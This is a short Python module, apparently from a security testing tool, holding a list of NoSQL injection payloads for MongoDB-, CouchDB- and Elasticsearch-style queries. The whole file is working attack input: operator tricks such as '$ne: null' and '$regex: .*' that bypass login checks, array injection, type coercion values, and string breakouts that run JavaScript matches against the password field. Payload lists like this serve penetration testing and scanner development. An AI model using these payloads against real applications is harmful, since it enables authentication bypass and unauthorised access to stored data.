# payloads/nosqli.py
"""
NoSQL Injection payloads (MongoDB/CouchDB/Elasticsearch-style).
Focus on operators and type coercion commonly seen in JSON-based filters.
"""

nosqli_payloads = [
    # Boolean bypass via operators
    '{"$ne": null}',
    '{"$gt": ""}',
    '{"$regex": ".*"}',
    '{"username": {"$ne": null}}',
    '{"password": {"$exists": true}}',

    # Array injection
    '["$ne", ""]',
    '["$gt"]',

    # Type coercion tricks
    'true',
    'false',
    'null',

    # Query expansion inline
    'admin" || ""=="',
    'admin" && ""=="" && "',

    # Mongo OR payload embedded in string params
    'admin\' && this.password.match(/.*/)//',
]
